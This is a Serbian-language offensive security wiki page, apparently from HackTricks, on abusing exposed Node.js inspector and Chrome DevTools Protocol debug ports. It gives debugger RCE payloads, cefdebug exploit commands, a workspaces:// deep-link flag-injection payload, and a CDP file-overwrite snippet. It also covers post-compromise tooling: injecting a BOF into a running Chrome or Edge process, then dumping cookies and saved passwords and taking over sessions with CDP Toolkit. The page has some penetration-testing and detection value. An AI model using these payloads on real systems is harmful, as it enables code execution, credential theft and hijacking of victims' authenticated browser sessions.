# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Zloupotreba Node inspektora/CEF debagera

{{#include ../../banners/hacktricks-training.md}}

Istorijski praktični primeri uključuju vodič za Multimaster i napad na debager Visual Studio Code-a CVE-2019-1414; posmatrajte ih kao kontekst specifičan za određenu verziju, umesto da pretpostavljate da svaki aktuelni cilj Electron ili Chromium izlaže iste primitive.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

[Iz dokumentacije](https://nodejs.org/learn/getting-started/debugging): Kada se pokrene pomoću prekidača `--inspect`, Node.js proces osluškuje zahteve klijenta za otklanjanje grešaka. Pod **razumevanim** podešavanjima, osluškivaće na hostu i portu **`127.0.0.1:9229`**. Svakom procesu se takođe dodeljuje **jedinstveni** **UUID**.<sup>[[4]](#references)</sup>

Klijenti inspektora moraju znati i navesti adresu hosta, port i UUID da bi se povezali. Puna URL adresa izgledaće otprilike ovako: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Pošto **debager ima pun pristup Node.js okruženju za izvršavanje**, zlonamerni akter koji može da se poveže na ovaj port možda će moći da izvršava proizvoljan kod u ime Node.js procesa (**potencijalno podizanje privilegija**).<sup>[[4]](#references)</sup>

Postoji nekoliko načina za pokretanje inspektora:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Kada pokrenete proces koji se nadzire, pojaviće se nešto poput ovoga:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Procesi zasnovani na **CEF-u** (**Chromium Embedded Framework-u**) mogu da izlože debager pomoću opcije `--remote-debugging-port=9222`. Time se pregledač izlaže preko [**Chrome DevTools protokola**](https://chromedevtools.github.io/devtools-protocol/), a ne preko Node.js inspektora, tako da korisni tereti zasnovani na Node.js `process` objektu nisu direktno primenljivi po podrazumevanim podešavanjima.<sup>[[2]](#references)[[5]](#references)</sup>

Kada pokrenete pregledač u režimu otklanjanja grešaka, pojaviće se nešto poput ovoga:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Enumerisanje CDP krajnje tačke i upravljanje njome

HTTP krajnje tačke za otkrivanje razlikuju WebSocket za **pregledač** od WebSocket-ova za pojedinačne **ciljeve** (karticu, radnik, ekstenziju itd.). Zatražite `/json/version` za krajnju tačku pregledača, a `/json/list` za ciljeve; zatim se vraćene vrednosti `webSocketDebuggerUrl` mogu direktno koristiti za upravljanje pomoću poruka nalik JSON-RPC-u iz CDP-a.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Na primer, povežite se pomoću `websocat "$BROWSER_WS"` i pošaljite `{"id":1,"method":"Target.getTargets"}` ili `{"id":2,"method":"Storage.getCookies"}`. Na cilju stranice (`websocat "$PAGE_WS"`), `Runtime.evaluate` se izvršava u tom rendereru, a `Page.captureScreenshot` vraća snimak ekrana kodiran u base64 formatu. `document.cookie` ne može da otkrije kolačiće `HttpOnly`, dok `Storage.getCookies` traži od pregledača pristup skladištu kolačića.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Pregledači, WebSocket-i i politika istog porekla <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Veb-sajtovi otvoreni u veb-pregledaču mogu da šalju WebSocket i HTTP zahteve u skladu sa bezbednosnim modelom pregledača. Neophodna je **početna HTTP veza** da bi se **dobio jedinstveni ID sesije debagera**. **Politika istog porekla** **sprečava** veb-sajtove da uspostave **ovu HTTP vezu**. Radi dodatne zaštite od [**napada DNS ponovnim povezivanjem**](https://en.wikipedia.org/wiki/DNS_rebinding), Node.js proverava da li zaglavlja **„Host“** za vezu precizno navode ili **IP adresu** ili **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Ove **bezbednosne mere sprečavaju iskorišćavanje inspektora** za pokretanje koda **samo slanjem HTTP zahteva** (što bi se moglo uraditi iskorišćavanjem ranjivosti SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Pokretanje inspektora u aktivnim procesima

Možete poslati **signal SIGUSR1** aktivnom Node.js procesu kako biste pokrenuli **inspektor** na podrazumevanom portu. Međutim, imajte na umu da morate imati dovoljne privilegije, pa vam to može omogućiti **privilegovan pristup informacijama unutar procesa** , ali ne i direktno podizanje privilegija.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Ovo je korisno u kontejnerima jer **gašenje procesa i pokretanje novog** sa opcijom `--inspect` **nije moguće** jer će **kontejner** biti **ugašen** zajedno sa procesom.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Povezivanje sa inspektorom/otklanjačem grešaka

Da biste se povezali sa **pregledačem zasnovanim na Chromiumu**, možete pristupiti URL adresama `chrome://inspect` ili `edge://inspect` za Chrome, odnosno Edge. Klikom na dugme Configure treba proveriti da li su **ciljni host i port** ispravno navedeni. Slika prikazuje primer daljinskog izvršavanja koda (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Nakon toga će se pojaviti URL za pristup programu za otklanjanje grešaka, npr. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Povezivanje sa inspektorom/otklanjačem grešaka: Da biste se povezali sa pregledačem zasnovanim na Chromiumu,...](<../../images/image (674).png>)

Pomoću **komandne linije** možete se povezati sa otklanjačem grešaka/inspektorom pomoću:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Alat [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) omogućava da **pronađete inspektore** koji rade lokalno i da u njih **ubacite kod**.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Imajte na umu da **RCE eksploiti za NodeJS neće raditi** ako ste povezani sa pregledačem putem [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) (potrebno je da pregledate API i pronađete zanimljive stvari koje možete da uradite pomoću njega).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE u NodeJS Debuggeru/Inspectoru

> [!TIP]
> Ako ste došli ovde tražeći kako da ostvarite [**RCE putem XSS-a u Electronu, pogledajte ovu stranicu.**](../../desktop-application-security/electron-desktop-apps/index.html)

Neki uobičajeni načini za postizanje **RCE-a** kada možete da se **povežete** sa Node **inspektorom** uključuju korišćenje nečega poput ovoga (izgleda da ovo **neće raditi pri povezivanju putem Chrome DevTools protokola**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Sadržaji za Chrome DevTools Protocol

API možete pogledati ovde: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
U ovom odeljku ću samo navesti zanimljive stvari za koje sam pronašao da su ih ljudi koristili za iskorišćavanje ovog protokola.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Ograničenje podrazumevanog profila u Chromeu 136+

Počevši od **Chromea 136**, Chrome ignoriše opcije `--remote-debugging-port` i `--remote-debugging-pipe` kada se koriste sa **podrazumevanim direktorijumom Chrome podataka**. Ova opcija mora da se koristi uz nestandardni `--user-data-dir`, čiji zaseban ključ za šifrovanje i izolovano stanje pregledača sprečavaju da jednostavna tehnika zasnovana na zastavicama izloži uobičajeni profil korisnika sa aktivnim sesijama. Ne treba pretpostavljati da se ovo ograničenje, specifično za Chrome, odnosi i na starije verzije Chromea, Chrome for Testing, aplikacije Electron/CEF ili druge izvedenice Chromiuma bez prethodne provere.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Дакле, то што је покренут Chrome процес са параметром `--remote-debugging-port`, само по себи **не** доказује да је CDP постао активан. Проверите да ли слушалац ради и проверите `/json/version`, па утврдите који профил га заправо подржава.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Убризгавање параметара путем дубинских веза

У [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), Rhino Security је открио да је апликација заснована на CEF-у **регистровала прилагођени UR**I у систему (workspaces://index.html) који је примао целу URI адресу, а затим **покретао апликацију засновану на CEF-у** са конфигурацијом делимично формираном на основу те URI адресе.<sup>[[8]](#references)</sup>

Откривено је да су параметри URI адресе декодирани из URL формата и коришћени за покретање основне CEF апликације, што је кориснику омогућавало да **убаци** заставицу **`--gpu-launcher`** у **командну линију** и изврши произвољне радње.<sup>[[8]](#references)</sup>

Дакле, корисни терет попут овог:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Покренуће calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Преписивање датотека

Промените фасциклу у коју ће се **сачувати преузете датотеке** , па преузмите датотеку којом ћете **преписати** често коришћени **изворни код** апликације својим **злонамерним кодом**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE и ексфилтрација путем WebDriver-а

STAR Labs је показао да изложене услуге WebDriver/CDP могу омогућити произвољно читање датотека и RCE; у неким конфигурацијама, DNS rebinding може довршити ланац експлоатације.<sup>[[9]](#references)</sup>

WebDriver услуга ChromeDriver-а разликује се од Chrome DevTools-а/CDP-а. Његова могућност [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) бира извршну датотеку прегледача која се покреће за нову сесију. Ако непривилеговани позивалац може да приступи услузи ChromeDriver-а која ради као root и да захтева сесију уз путању до извршне датотеке коју сам контролише, то покретање може прећи границу привилегија услуге. Празан одговор `/sessions` не утврђује да ли је могуће креирати нове сесије. Пре него што закључите да је овај пут употребљив, проверите власника процеса, стварну доступност слушаоца, овлашћења за сесије, приступ извршној датотеци и мере ограничења; само име процеса или уобичајени порт нису довољни. [Google-ове безбедносне смернице](https://developer.chrome.com/docs/chromedriver/security-considerations) препоручују покретање ChromeDriver-а под непривилегованим налогом. Пасивно пописивање не би требало да креира WebDriver сесију.

За додатне историјске случајеве везане за аутоматизацију прегледача и безбедност Chromium-а, погледајте извештај Counter WebDriver и проблеме Project Zero-а 773, 1742 и 1944.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Омогућавање CDP-а у покренутом Chromium процесу

Ограничење Chrome-а за подразумевани профил блокира само начин активирања преко командне линије. Уз довољан приступ процесу прегледача под истим корисником, оригинални [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) и Cobalt Strike [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) позивају Chromium-ову неизвезену функцију `content::DevToolsAgentHost::StartRemoteDebuggingServer` унутар већ покренутог `chrome.exe` или `msedge.exe`. Крајња тачка стога припада стварном профилу, задржавајући његове картице, проширења, колачиће и аутентификовано стање.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

За уобичајене x64 Chrome/Edge процесе, BOF проналази прозор прегледача и учитани `chrome.dll`/`msedge.dll`, скенира удаљени PE за маскиране потписе, додељује стубове и блок контекста, привремено замењује процедуру прозора, и шаље завршни позив на **UI нит** прегледача. Релевантни улази за време извршавања су `StartRemoteDebuggingServer`, Chromium-ов `operator new`, `TCPServerSocketFactory::CreateForHttpServer` и фабрички vtable. Извршавање се прекида ако било који обавезни потпис нема јединствено поклапање.<sup>[[15]](#references)[[16]](#references)</sup>

BOF прихвата режим прегледача и опциони порт. Његова помоћна скрипта затим може да провери крајњу тачку и прикупи колачиће; `chrome-iso` је засебан пут за границу Windows изолације процеса у Chrome-у.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Пут `chrome-iso` користи само ручице са ограниченим упитима ка изолованом процесу. Проналази инсталирани `chrome.dll` чија се величина PE слике подудара са живим процесом, разрешава симболе из те локалне слике, и користи Chromium-ов `WindowImpl` диспечер уз синхрони `WM_COPYDATA` и постојећу User32 куку у слици да би приступио UI нити.<sup>[[16]](#references)</sup>

> [!WARNING]
> Ово је техника **манипулације процесом прегледача након компромитовања** , а не заобилажење мрежне аутентификације. Зависи од верзије јер релевантни C++ симболи нису извезени и могу се променити након ажурирања прегледача.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Освежавање потписа након ажурирања прегледача

Користите тачно ону верзију датотеке `chrome.dll` или `msedge.dll` која је инсталирана на циљу и одговарајући PDB. `symchk.exe` из Windows SDK-а преузима симболе; скрипте у репозиторијуму затим проналазе `StartRemoteDebuggingServer`, изводе улазе за алокатор/фабрику сокета или проверавају сваки потпис уграђен у BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Резултат без погодака или са више погодака не сме се заменити произвољном адресом. Ако се познати образац `operator new` или `CreateForHttpServer` превише променио да би послужио за прављење нове маске, употребите `pe_signature_finder.py` са PDB-ом да прегледате тај симбол и изведете низ бајтова који је јединствен у циљном модулу.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Извлачење података из аутентификованог прегледача помоћу CDP Toolkit-а

Ова техника не дешифрује App-Bound Encryption (ABE) ван мреже нити уклања везивање за уређај. Уместо тога, легитимни прегледач третира као **оракул за дешифровање и посредник за аутентификовану интеракцију**: `Storage.getCookies` тражи од прегледача у раду његово складиште колачића, док токови рада за навигацију и пренос екрана задржавају захтеве, складиште, пословну аутентификацију и понашање везано за уређај унутар постојећег прегледача жртве.<sup>[[17]](#references)[[18]](#references)</sup>

Након прослеђивања CDP слушаоца на loopback адреси кроз операторов pivot, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) може да наброји и прикупи уобичајене артефакте.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` и `tabs screenshot` су углавном омотачи око `/json/version`, листе циљева, `Storage.getCookies` и `Page.captureScreenshot`. За историју, обележиваче, проширења и метаподатке лозинки потребан је привремени WebUI циљ `chrome://`/`edge://`: алат сачека да се површина прикаже, прегледа њен модел или DOM, прикупи резултат, и затвори циљ.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` иде корак даље: отвара стварно извориште сачуваних пријава, поставља фокус на поље за акредитив, бира изворни предлог за аутоматско попуњавање помоћу CDP улазних догађаја и чита попуњене вредности. Poreklo/port/putanja moraju se u velikoj meri podudarati sa domenom sačuvane lozinke; vidljivi režim je pouzdan podrazumevani izbor jer je iskačući prozor sa predlozima izvorni deo korisničkog interfejsa pregledača.<sup>[[17]](#references)[[18]](#references)</sup>

Za interakciju uživo, `browser-takeover screencast` prenosi kadrove i šalje ulazne podatke stvarnoj meti (uključujući pozadinske režime ili režime van ekrana). `browser-takeover proxy` umesto toga lokalno prihvata HTTP i HTTPS `CONNECT` zahteve i šalje uzvodne zahteve preko skrivenih Chrome meta, a kada skrivene mete nisu dostupne, koristi kartice u pozadini; time se čuvaju mrežni/autentifikacioni kontekst žrtve, ali je postupak manje veran za složene klijentske aplikacije jer pregledač operatera prikazuje vraćeni sadržaj.<sup>[[17]](#references)[[18]](#references)</sup>

Pri otkrivanju nemojte se oslanjati samo na telemetriju komandne linije `--remote-debugging-*`: povežite je i sa neobičnim ručicama i memorijskim operacijama nad procesima pregledača (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, kreiranje niti), ubacivanjem DLL-ova i neočekivanim lokalnim priključnim utičnicama za osluškivanje u vlasništvu Chrome-a/Edge-a.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Nakon eksploatacije

U stvarnom okruženju, **nakon kompromitovanja** korisničkog računara koji koristi pregledač zasnovan na Chromium-u, istorijski se primenjivala tehnika ponovnog pokretanja pregledača sa uključenim otklanjanjem grešaka i prosleđivanja lokalnog porta. Time se može izložiti stanje pregledanja žrtve u proizvodima/verzijama koje još uvek prihvataju izabrani profil, ali Chrome 136+ to neće dozvoliti u podrazumevanom direktorijumu podataka.<sup>[[7]](#references)[[14]](#references)</sup>

Izvorna komanda za ponovno pokretanje prikazana je u nastavku za starije/verzijski specifične mete. Druga komanda je podržani način za aktuelni Chrome, ali kreira izolovani profil umesto da ponovo otvori uobičajeno, autentifikovano stanje žrtve.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Za tehnike ponovnog pokretanja Chromium-a, proširenja i CDP-a specifične za macOS pogledajte [Ubacivanje koda u Chromium na macOS-u](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [HackTheBox – Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug – alat za inspekciju i iskorišćavanje CEF/Chromium otklanjanja grešaka](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: daljinsko izvršavanje koda u Visual Studio Code-u preko Chrome DevTools Debugger-a](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Vodič za otklanjanje grešaka u Node.js-u – Početak](https://nodejs.org/learn/getting-started/debugging)
- [5] [Protokol Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 – prikaz rešenja: saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Nakon eksploatacije: zloupotreba Chrome-ove funkcije za otklanjanje grešaka radi daljinskog posmatranja i upravljanja sesijama pregledanja](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: daljinsko izvršavanje koda u AWS WorkSpaces-u](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Pričaš li sa mnom? – daljinsko izvršavanje koda preko WebDriver-a uz DNS ponovno povezivanje i CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver – od bota do daljinskog izvršavanja koda](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero, prijava 773 (praćenje grešaka u Chromium-u)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero, prijava 1742 (praćenje grešaka u Chromium-u)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero, prijava 1944 (praćenje grešaka u Chromium-u)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Promene prekidača za daljinsko otklanjanje grešaka radi poboljšanja bezbednosti - Chrome za programere](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Ubacivanje CDP-a u pokrenuti pregledač Edge: detaljan uvid u instrumentaciju pregledača tokom rada](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Povratak čudovišta iz kolačića](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
